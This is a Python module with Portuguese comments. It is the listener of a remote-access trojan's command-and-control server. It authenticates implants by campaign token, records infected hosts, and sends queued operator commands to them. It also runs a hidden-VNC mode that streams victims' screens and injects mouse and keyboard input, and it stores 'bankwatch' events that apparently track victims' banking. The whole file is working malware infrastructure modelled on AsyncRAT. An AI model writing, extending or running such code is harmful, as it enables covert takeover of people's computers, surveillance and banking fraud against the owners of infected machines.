"""Listener TCP :4444 — o protocolo do implant (framing XOR).

Comportamento (protocolo pull): o implant conecta, manda o quadro REG|
(registro B1), e aguarda comandos. O server:
  1. lê o REG, valida campanha+token, upsert host, abre sessão
  2. enfileira comandos pendentes (tasks) e responde
  3. loop: leitura de respostas/eventos + escrita de tarefas da fila
"""

import asyncio
import json
import socket as socketlib
import struct

from . import db, state, vnc
from .crypto import send_frame_async

LISTEN_PORT = 4444

# campanhas aceitas (campanha → token).
# Fonte: /app/conf/campaigns.json (volume docker) ou fallback dev.
# Formato: {"campanha": "token", ...}
CAMPAIGNS: dict[str, str] = {
    "dev": "devtoken",
    "acme": "deadbeef01",
}


def load_campaigns(path: str | None = None) -> None:
    """Carrega/renicia campanhas do arquivo de conf (chamado no boot
    e pelo endpoint POST /api/campaigns/reload)."""
    import os
    path = path or os.environ.get("RATDV_CONF", "/app/conf/campaigns.json")
    try:
        with open(path, encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, dict):
            CAMPAIGNS.update(data)
            print(f"[*] campanhas carregadas de {path}: {list(data)}")
    except FileNotFoundError:
        print(f"[*] conf de campanhas ausente ({path}) — usando default")


async def handle_implant(reader: asyncio.StreamReader,
                          writer: asyncio.StreamWriter) -> None:
    peer = ":".join(map(str, writer.get_extra_info("peername")[:2]))
    host_id = None
    session_id = None
    try:
        # --- 1. registro (primeiro quadro) ---
        raw = await asyncio.wait_for(reader.read(4), timeout=10)
        if len(raw) < 4:
            return
        (ln,) = struct.unpack(">I", raw)
        if ln == 0 or ln > 64 * 1024 * 1024:
            return
        payload = await asyncio.wait_for(reader.readexactly(ln), timeout=10)
        from .crypto import crypt_buf
        reg = crypt_buf(payload).decode(errors="replace")
        try:
            data = json.loads(reg)
        except json.JSONDecodeError:
            print(f"[*] handshake não-JSON: {reg[:80]}")
            return

        campaign = data.get("campaign", "")
        token = data.get("token", "")
        if CAMPAIGNS.get(campaign) != token:
            writer.close()
            return

        # conexão de STREAM dedicada (padrão AsyncRAT): o REGSTREAM
        # mapeia este writer ao host e o handler vira puro pipe VNC
        if data.get("stream"):
            from . import vnc as vncmod
            host_id = db.q("SELECT id FROM hosts WHERE hw=?",
                           (data.get("hw", ""),))
            if not host_id:
                writer.close()
                return
            hid = host_id[0][0]
            hidden = bool(data.get("hidden"))
            print(f"[*] stream dedicado conectado host_id={hid} "
                  f"hidden={hidden}")
            # o pump do VNC passa a usar ESTE writer para frames/input;
            # o modo VNC do handle_implant principal não precisa mais
            # mandar STREAM (o dedicado já streama)
            vncmod.vnc_bind_writer(hid, writer, hidden)
            try:
                while True:
                    frame = await asyncio.wait_for(
                        _read_jpeg_frame(reader), timeout=120.0)
                    if frame is None:
                        break
                    if len(frame) > 13 and frame[0:1] == b"F":
                        vncmod.vnc_push_frame(hid, frame)
            except (asyncio.IncompleteReadError, asyncio.TimeoutError):
                pass
            finally:
                vncmod.vnc_unbind_writer(hid, writer)
            return

        host_id = db.upsert_host(campaign, data.get("hw", ""),
                                 data.get("host", ""), data.get("user", ""))
        session_id = db.new_session(host_id, peer)
        # keepalive TCP: NAT do provedor derruba conexões idle
        sock = writer.get_extra_info("socket")
        sock.setsockopt(socketlib.SOL_SOCKET, socketlib.SO_KEEPALIVE, 1)
        # TCP_NODELAY: input de mouse/teclado sai imediato (sem Nagle)
        sock.setsockopt(socketlib.IPPROTO_TCP, socketlib.TCP_NODELAY, 1)
        if hasattr(socketlib, "TCP_KEEPIDLE"):
            sock.setsockopt(socketlib.IPPROTO_TCP, socketlib.TCP_KEEPIDLE, 15)
            sock.setsockopt(socketlib.IPPROTO_TCP, socketlib.TCP_KEEPINTVL, 5)
        g_host_id_ctx = host_id
        # sessão anterior morreu: tasks 'sent' sem resposta viram done
        # (não podem entrar na frente do FIFO de correlação)
        db.ex("UPDATE tasks SET status='done', result='(perdida: sessão "
              "reiniciada)' WHERE host_id=? AND status='sent'", (host_id,))
        # o implante novo não está streamando: active órfão deixaria o
        # listener pular o re-envio do STREAM (modo morto até o TTL)
        vnc.vnc_deactivate(host_id)
        print(f"[+] implant registrado: {campaign} {data.get('host')}"
              f"\\{data.get('user')} hw={data.get('hw')} (host_id={host_id})")
        state.ui_event.set()

        # --- 2. loop de operação ---
        while True:
            # modo VNC: se o operador pediu, manda STREAM na conexão atual
            if vnc.vnc_requested(host_id) and not vnc.vnc_active(host_id):
                from .crypto import crypt_buf as _cb2
                # drena QUALQUER quadro pendente do protocolo normal
                # (PONG do heartbeat, respostas atrasadas) antes do
                # STREAM — senao o read do F-frame cru dessincroniza
                for _ in range(10):
                    try:
                        ln4 = await asyncio.wait_for(
                            reader.readexactly(4), timeout=0.2)
                        (ln,) = struct.unpack(">I", ln4)
                        if ln == 0 or ln > 64 * 1024 * 1024:
                            break
                        await asyncio.wait_for(
                            reader.readexactly(ln), timeout=2.0)
                    except (asyncio.TimeoutError,
                            asyncio.IncompleteReadError):
                        break  # fio limpo
                # stop pendente (viewer fechou): 'S' isolado ao implant
                if vnc.vnc_stop_pending(host_id):
                    vnc.vnc_clear_stop(host_id)
                    vnc.vnc_deactivate(host_id)
                    vnc.vnc_stop(host_id)
                    print(f"[*] VNC: ciclo encerrado host_id={host_id}")
                else:
                    stream_cmd = b"STREAM|hidden" if vnc.vnc_hidden(host_id) else b"STREAM"
                    await send_frame_async(writer, stream_cmd)
                    print(f"[*] VNC: STREAM gatilho enviado ao host_id={host_id} (hidden={vnc.vnc_hidden(host_id)})")

            # modo VNC ativo: o implante abriu o DEDICADO (REGSTREAM) —
            # os frames/input fluem por lá; o principal apenas aguarda
            # o dedicado existir (pump dedicado cuida de tudo)
            if vnc.vnc_active(host_id):
                if (inp := vnc.vnc_pop_input(host_id)) is not None:
                    from .crypto import crypt_buf
                    w = vnc.vnc_writer(host_id, vnc.vnc_hidden(host_id))
                    if w is not None:
                        w.write(struct.pack(">I", len(inp)) + inp)
                        await w.drain()
                    else:
                        # dedicado ainda não bound: manda pelo principal
                        # (compat até o dedicado conectar)
                        writer.write(struct.pack(">I", len(inp)) + inp)
                        await writer.drain()
                # tarefas enfileiradas durante o VNC: escape X + texto
                # (o implante processa via streamCommandHook e responde)
                while True:
                    row = db.q("SELECT id, command FROM tasks WHERE "
                               "host_id=? AND status='pending' ORDER BY "
                               "id ASC LIMIT 1", (host_id,))
                    if not row or len(row[0]) < 2:
                        break
                    from .crypto import crypt_buf
                    # escape X: magic + taskid(4B BE) + comando texto
                    esc = (b"X" + struct.pack(">I", row[0][0]) +
                           str(row[0][1]).encode())
                    print(f"[*] VNC escape X: task {row[0][0]} mandado")
                    writer.write(struct.pack(">I", len(esc)) +
                                 crypt_buf(esc))
                    await writer.drain()
                    db.q("UPDATE tasks SET status='sent' WHERE id=?",
                         (row[0][0],))
                    # se um ERR/resultado chegou antes (capture indisponível
                    # etc.), associa à task mandada agora
                    if _last_x_result:
                        res = _last_x_result.pop(0)
                        db.q("UPDATE tasks SET status='done', result=? "
                             "WHERE id=?", (res, row[0][0]))
                    # descarta o comando correspondente da fila asyncio
                    # (o dreno normal reenviaria — dupla execução)
                    try:
                        q = state.get_queue(host_id)
                        head = q.get_nowait()
                        if head != str(row[0][1]):
                            q.put_nowait(head)  # não era o mesmo: devolve
                    except asyncio.QueueEmpty:
                        pass
                try:
                    frame = await asyncio.wait_for(
                        _read_jpeg_frame(reader), timeout=60.0)
                except asyncio.TimeoutError:
                    continue
                if frame is None:
                    break
                if len(frame) > 13 and frame[0:1] == b"F":
                    vnc.vnc_push_frame(host_id, frame)  # 'F'+w+h+len+JPEG
                    print(f"[*] VNC frame {len(frame)}B empilhado")
                    if vnc.vnc_push_frame and frame and (frame_count := getattr(vnc, "_fc", 0)) < 3:
                        pass
                elif frame[0:1] == b"S":
                    pass  # stop do implant — vnc_stop acontece no finally
                continue

            # manda TODAS as tarefas pendentes da fila
            while True:
                try:
                    cmd = state.get_queue(host_id).get_nowait()
                except asyncio.QueueEmpty:
                    break
                await send_frame_async(writer, cmd.encode())
                row = db.q("SELECT id FROM tasks WHERE host_id=? AND "
                           "status='pending' ORDER BY id ASC LIMIT 1",
                           (host_id,))
                if row:
                    db.ex("UPDATE tasks SET status='sent' WHERE id=?",
                          (row[0]["id"],))

            # lê resposta/evento com timeout; no timeout manda PING
            # (heartbeat de aplicação — mantém o NAT do alvo vivo)
            try:
                frame = await asyncio.wait_for(
                    _read_frame_async(reader), timeout=15.0)
            except asyncio.TimeoutError:
                await send_frame_async(writer, b"PING")
                continue
            if frame is None:
                break
            if frame[:4] == b"PONG":
                continue   # reply de heartbeat — não registra
            # em modo VNC: mensagens de texto do implante vão ao WS
            if vnc.vnc_active(host_id) and frame[:4] == b"ERR|":
                v = vnc._vnc.get(host_id)
                if v:
                    v["frames"].put_nowait(frame)
                continue
            handle_frame(host_id, frame)

    except (asyncio.TimeoutError, ConnectionError, asyncio.IncompleteReadError):
        pass
    finally:
        if session_id:
            db.close_session(session_id)
        if host_id:
            print(f"[-] implant desconectou (host_id={host_id})")
            state.ui_event.set()
        writer.close()


g_host_id_ctx = 0
_last_x_result: list[str] = []


async def _read_jpeg_frame(reader: asyncio.StreamReader) -> bytes | None:
    """Quadro JPEG cru do implant: 'F'+w(4)+h(4)+len(4)+jpeg (sem cifra).
    Ressincroniza: consome bytes até achar o magic 'F' (PONG/respostas
    pendentes podem intercalar no fio)."""
    while True:
        b0 = await reader.readexactly(1)
        if b0 == b"F":
            rest = await reader.readexactly(12)
            hdr = b"F" + rest
            (ln,) = struct.unpack(">I", hdr[9:13])
            if ln == 0 or ln > 64 * 1024 * 1024:
                return None
            jpeg = await reader.readexactly(ln)
            return hdr + jpeg
        if b0 == b"X":
            # resposta de escape X: X + A5 + taskid(4B) + len4 + texto
            nxt = await reader.readexactly(1)
            if nxt == b"\xa5":
                id4 = await reader.readexactly(4)
                (task_id,) = struct.unpack(">I", id4)
                ln4 = await reader.readexactly(4)
                (ln,) = struct.unpack(">I", ln4)
                if 0 < ln <= 64 * 1024 * 1024:
                    text = (await reader.readexactly(ln)).decode(
                        errors="replace")
                    print(f"[*] VNC X-resp: task_id={task_id} len={ln} texto={text[:40]}")
                    db.ex("UPDATE tasks SET status='done', result=? "
                          "WHERE id=?", (text, task_id))
                continue
            # 'X' sem A5: byte solto de JPEG — volta ao loop
            continue
        # não-'F': quadro do protocolo normal (4B length + payload
        # cifrado) — PONG, ERR do capture, respostas de escape X
        try:
            ln4 = b0 + await reader.readexactly(3)
            (ln,) = struct.unpack(">I", ln4)
            if ln == 0 or ln > 64 * 1024 * 1024:
                return None
            payload = await reader.readexactly(ln)
            from .crypto import crypt_buf
            text = crypt_buf(payload).decode(errors="replace")
            if text.startswith("ERR|"):
                print(f"[*] VNC ERR do implant: {text[:80]}")
                _last_x_result.append(text)
                # o implante reportou falha no stream: desativa o modo
                # (não há mais F-frames vindo — o loop interno travaria)
                vnc.vnc_deactivate(host_id)
                continue
            # PONG e outros: descartados (heartbeat)
        except (asyncio.IncompleteReadError, asyncio.LimitOverrunError):
            return None

async def _read_frame_async(reader: asyncio.StreamReader) -> bytes | None:
    raw = await reader.readexactly(4)
    (ln,) = struct.unpack(">I", raw)
    if ln == 0 or ln > 64 * 1024 * 1024:
        return None
    payload = await reader.readexactly(ln)
    from .crypto import crypt_buf
    return crypt_buf(payload)


def handle_frame(host_id: int, frame: bytes) -> None:
    """Processa quadro do implant: resposta de tarefa ou EVENT."""
    text = frame.decode(errors="replace")
    if text.startswith("EVENT|"):
        # evento do bankwatch (JSON) — registra e notifica a UI
        payload = text[6:]
        event_id = db.ex("INSERT INTO events (host_id, kind, data) "
                         "VALUES (?,?,?)", (host_id, "bankwatch", payload))
        print(f"[*] evento de host_id={host_id}: {payload[:120]}")
        state.ui_event.set()
    else:
        # resposta de comando (texto) — anexa À PRIMEIRA task enviada
        # (FIFO: o drain manda em ordem, o implante responde em ordem;
        # associar à "última" invertia quando 2+ drenavam juntas)
        row = db.q("SELECT id FROM tasks WHERE host_id=? AND status='sent' "
                   "ORDER BY id ASC LIMIT 1", (host_id,))
        if row:
            db.ex("UPDATE tasks SET status='done', result=?, "
                  "completed_at=CURRENT_TIMESTAMP WHERE id=?",
                  (text, row[0]["id"]))
        else:
            db.ex("INSERT INTO events (host_id, kind, data) "
                  "VALUES (?,?,?)", (host_id, "output", text))
        print(f"[*] resposta host_id={host_id}: {text[:120]}")


async def start_listener(port: int = LISTEN_PORT) -> None:
    load_campaigns()
    db.init()
    server = await asyncio.start_server(handle_implant, "0.0.0.0", port)
    print(f"[*] listener XOR ativo na porta {port}")
    async with server:
        await server.serve_forever()
